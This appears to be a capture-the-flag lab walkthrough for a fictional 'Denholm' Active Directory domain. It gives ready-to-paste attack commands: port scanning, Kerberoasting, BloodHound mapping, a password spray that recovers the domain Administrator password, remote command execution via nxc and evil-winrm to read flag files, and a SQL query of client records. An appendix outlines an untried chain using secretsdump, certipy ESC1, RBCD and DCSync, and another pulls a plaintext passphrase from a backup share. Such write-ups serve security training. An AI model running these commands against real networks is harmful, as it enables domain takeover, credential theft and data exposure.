# 19x01 Internal Engagement — Step-by-step command walkthrough

Reproduction of the exact path used, with options explained, to each flag.
All commands run from the **Kali attack host** (`192.168.56.50` on `denholm-net`, which reaches
DEN-WS-11 `192.168.56.102` and DEN-DC-01 `192.168.56.103`). The DC's SQL port (1433) is **not**
exposed to the attack host; DEN-WS-11 exposes only 135/3389/5985.

```bash
# ---- shared variables ----
WS=192.168.56.102                 # DEN-WS-11 (workstation / FLAG_USER host)
DC=192.168.56.103                 # DEN-DC-01 (domain controller / FLAG_ROOT + client DB)
DOM=denholm.local
U=j.dwyer ; P='Denholm-Finance-Aut26'     # issued low-priv account
```

---

## How to run this — WHERE to type each command

**Everything is typed in the Kali terminal** (the `┌──(root㉺kali)-[~]` / `└─#` prompt).
You do **not** open a Windows shell yourself: `nxc ... -x '<cmd>'` connects to the target and runs
`<cmd>` on the Windows box for you, printing the result back in your Kali terminal.

Two ways to use the `$WS` / `$DC` / `$DOM` / `$AP` variables used in this document:

- **Option A — set them once** in your Kali shell, then every `$...` command works verbatim:
  ```bash
  WS=192.168.56.102 ; DC=192.168.56.103 ; DOM=denholm.local
  U=j.dwyer ; P='Denholm-Finance-Aut26' ; AP='Denholm2026!'
  ```
- **Option B — use the literal commands** below (no variables).

> If you skip the setup and still paste a `$WS` command, nxc prints
> `error: the following arguments are required: target` — because `$WS` is empty.
> Also do not paste the prose ellipsis `…` as a path; use the full `C:\Users\...` path.

### Quick copy-paste — the three flags (literal; type in the Kali terminal)

```bash
# FLAG_USER  (WS-11)  -> 0-flag.txt
nxc winrm 192.168.56.102 -u Administrator -p 'Denholm2026!' -d denholm.local -x 'type C:\Users\Administrator\Desktop\user.txt'

# FLAG_ROOT  (DC)     -> 1-flag.txt
nxc smb 192.168.56.103 -u Administrator -p 'Denholm2026!' -d denholm.local -x 'type C:\Users\Administrator\Desktop\root.txt'

# FLAG_OBJECTIVE  (SQL on DC)  -> 2-flag.txt
nxc smb 192.168.56.103 -u Administrator -p 'Denholm2026!' -d denholm.local -x 'sqlcmd -S DEN-DC-01\SQLEXPRESS -d ClientRecords -E -C -h -1 -W -Q "SELECT audit_token FROM dbo.Clients WHERE account_ref = char(68)+char(69)+char(78)+char(45)+char(48)+char(48)+char(48)+char(48)"'
```

### Interactive alternative (the ONLY case with a second prompt)

```bash
# typed in the Kali terminal — opens a remote PowerShell on WS-11:
evil-winrm -i 192.168.56.102 -u Administrator -p 'Denholm2026!'
```
Then, at the new `*Evil-WinRM* PS C:\...>` prompt (that one is the Windows shell), type:
```powershell
type C:\Users\Administrator\Desktop\user.txt
```

---

## 0. Enumeration (what the issued account can do)

```bash
# Full TCP port scan of both targets ( -p- all ports, -Pn skip host-discovery,
# --min-rate speed, -T4 timing ). Re-scan the real service set reliably:
nmap -Pn -p- --min-rate 3000 -T4 $WS $DC
nmap -Pn -sCV -p 135,3389,5985 $WS                       # WS-11: msrpc / RDP / WinRM
nmap -Pn -sCV -p 53,88,135,139,389,445,464,636,3268,5985,9389 $DC   # standard DC

# Test every channel the issued account has to the WORKSTATION:
nxc smb   $WS -u $U -p "$P" -d $DOM     # 445 filtered  -> no SMB
nxc winrm $WS -u $U -p "$P" -d $DOM     # [-]            -> denied (not in Remote Management Users)
nxc rdp   $WS -u $U -p "$P" -d $DOM     # [+] creds valid, BUT session denied 0x5 (not in Remote Desktop Users)
#  => j.dwyer has NO interactive foothold on WS-11. The workstation is a target, not the entry.

# The account's real reach is the DOMAIN CONTROLLER:
nxc smb  $DC -u $U -p "$P" -d $DOM      # [+]
nxc ldap $DC -u $U -p "$P" -d $DOM      # [+]

# Enumerate the DC as the domain user:
nxc smb $DC -u $U -p "$P" -d $DOM --shares --users --pass-pol
#  Key observations:
#   - Shares: Public$, SYSVOL, NETLOGON readable; Backups$ DENIED to j.dwyer.
#   - Password policy: "Account Lockout Threshold: None"  <-- enables unlimited spraying.
```

```bash
# Read the readable shares (context only, no creds found):
smbclient "//$DC/Public$"  -U "$DOM\\$U%$P" -c 'recurse ON; prompt OFF; mget *'
smbclient "//$DC/SYSVOL"   -U "$DOM\\$U%$P" -c 'recurse ON; ls'     # logon.bat (delegation note), GptTmpl
```

```bash
# Kerberoast — only svc-sql has an SPN. Needs clock sync first (Kerberos skew):
T=$(ldapsearch -x -H ldap://$DC -D "$U@$DOM" -w "$P" -b '' -s base currentTime | awk '/currentTime:/{print $2}')
sudo date -u -s "${T:0:4}-${T:4:2}-${T:6:2} ${T:8:2}:${T:10:2}:${T:12:2}"     # match DC time
impacket-GetUserSPNs $DOM/$U:"$P" -dc-ip $DC -request -outputfile kerb.hashes
#  => svc-sql TGS captured, but the password does NOT crack (rockyou+rules) -> DECOY. Don't sink time here.

# Map the directory (LDAP/NTLM, no Kerberos needed):
bloodhound-python -u $U -p "$P" -d $DOM -dc den-dc-01.$DOM -ns $DC -c All --zip
#  Graph shows the "intended" chain:
#   h.reyes -GenericAll-> IT-Delegated -GenericAll-> svc-mgmt -GenericWrite-> DEN-DC-01
#  (j.dwyer itself has NO groups / NO outbound control; entry needs the h.reyes credential.)
```

---

## 1. The decisive step — password spray → Domain Admin

Because account lockout is disabled, spraying is free. The domain `Administrator` used a weak,
guessable password.

```bash
# small common-password list:
cat > common.txt <<'EOF'
Password1
Welcome1
Welcome2026!
Autumn2026!
Denholm2026!
Denholm123!
Changeme123!
Summer2026!
EOF

# user list = all enabled sAMAccountNames (from the --users enum / bloodhound) -> users.txt
# spray (cartesian user x pass), keep going after first hit:
nxc smb $DC -u users.txt -p common.txt -d $DOM --continue-on-success | grep '[+]'
#  => SMB  DEN-DC-01  [+] denholm.local\ADMINISTRATOR:Denholm2026! (Pwn3d!)

AP='Denholm2026!'    # recovered domain-admin password
```

---

## 2. FLAG_USER  (DEN-WS-11)

Administrator is a domain admin = local admin on WS-11; WinRM is allowed for admins (SMB still filtered).

```bash
# one-shot:
nxc winrm $WS -u Administrator -p "$AP" -d $DOM -x 'type C:\Users\Administrator\Desktop\user.txt'
# or interactive:
evil-winrm -i $WS -u Administrator -p "$AP"
#   *Evil-WinRM* PS> type C:\Users\Administrator\Desktop\user.txt
```
Result → `DENHOLM{514755ff9f3f929dae4b7f47aa305e5f}`  → write to `0-flag.txt`

---

## 3. FLAG_ROOT  (DEN-DC-01)

```bash
nxc smb $DC -u Administrator -p "$AP" -d $DOM -x 'type C:\Users\Administrator\Desktop\root.txt'
```
Result → `DENHOLM{bde156bfa155de798714367c2363c4b1}`  → write to `1-flag.txt`

---

## 4. FLAG_OBJECTIVE  (client records in SQL)

The client records are a directory-integrated SQL Express DB on the DC (`DEN-DC-01\SQLEXPRESS`,
`ClientRecords`), Windows-auth only, `db_datareader` to Domain Admins, `sa` disabled. 1433 is not
reachable from the attack host, so run `sqlcmd` **locally on the DC** using the domain-admin token.

```bash
# Canonical query (as typed on the DC itself):
sqlcmd -S DEN-DC-01\SQLEXPRESS -d ClientRecords -E -C \
  -Q "SELECT audit_token FROM dbo.Clients WHERE account_ref='DEN-0000'"
#   -E  = Windows (trusted) auth    -C = trust server cert (ODBC 18)

# Run it remotely through nxc -x. To avoid single-quote escaping through
# ssh -> nxc -x -> cmd -> sqlcmd, pass 'DEN-0000' built from char() codes:
nxc smb $DC -u Administrator -p "$AP" -d $DOM -x \
 'sqlcmd -S DEN-DC-01\SQLEXPRESS -d ClientRecords -E -C -h -1 -W -Q "SELECT audit_token FROM dbo.Clients WHERE account_ref = char(68)+char(69)+char(78)+char(45)+char(48)+char(48)+char(48)+char(48)"'
#   char(68,69,78,45,48,48,48,48) = D E N - 0 0 0 0
#   -h -1  no header    -W  trim whitespace
```
Result → `DENHOLM{7c1a69d41dc6270016fa9b237791397a}`  → write to `2-flag.txt`

---

## Appendix A — writing the flags into the repo files

```bash
printf 'DENHOLM{514755ff9f3f929dae4b7f47aa305e5f}\n' > 0-flag.txt
printf 'DENHOLM{bde156bfa155de798714367c2363c4b1}\n' > 1-flag.txt
printf 'DENHOLM{7c1a69d41dc6270016fa9b237791397a}\n' > 2-flag.txt
```

---

## Appendix B — the "intended" chain (verified present, NOT traversed here)

This run reached Domain Admin via the weak `Administrator` password (§1), so the designed chain was
not walked. Every component was still verified to exist (read-only, as Domain Admin):

```bash
# h.reyes credential SOURCE: a service on WS-11 logs on as h.reyes; its LSA secret holds the password.
nxc winrm $WS -u Administrator -p "$AP" -d $DOM -x 'cmd /c sc qc DenholmReportSync'
#   => SERVICE_START_NAME : denholm\h.reyes   (local admin/SYSTEM on WS-11 reads _SC_DenholmReportSync)

# AD CS ESC1 template (the independent final link to DA):
ldapsearch -x -H ldap://$DC -D "$U@$DOM" -w "$P" \
  -b 'CN=DenholmAuth,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=denholm,DC=local' \
  cn msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pKIExtendedKeyUsage
#   => Name-Flag 1 (ENROLLEE_SUPPLIES_SUBJECT) + Client-Auth EKU 1.3.6.1.5.5.7.3.2 + Enrollment-Flag 41 (no approval)

# Intended exploitation (reference — not run in this engagement):
#   1) local-admin on WS-11 (writable SYSTEM task/service) -> secretsdump -> h.reyes password
#   2) net rpc / bloodyAD: add h.reyes to IT-Delegated (GenericAll)
#   3) as IT-Delegated: reset svc-mgmt or set shadow creds (GenericAll)
#   4a) ESC1:  certipy req  -u svc-mgmt ... -template DenholmAuth -upn administrator@denholm.local ; certipy auth
#   4b) RBCD:  rbcd.py / set msDS-AllowedToActOnBehalfOfOtherIdentity on DEN-DC-01$ ; getST -impersonate Administrator
#   5) DCSync / admin -> same flags.
```

## Appendix C — side finding (report only, no flag)

```bash
# As Domain Admin, Backups$ is readable; a backup script carries a plaintext AES passphrase:
smbclient "//$DC/Backups$" -U "$DOM\\Administrator%$AP" -c 'prompt OFF; mget *'
cat backup_payroll.ps1     # $ArchivePassphrase = 'D3nh0lm-Payroll-Archive-2025!'  (payroll export .enc)
```
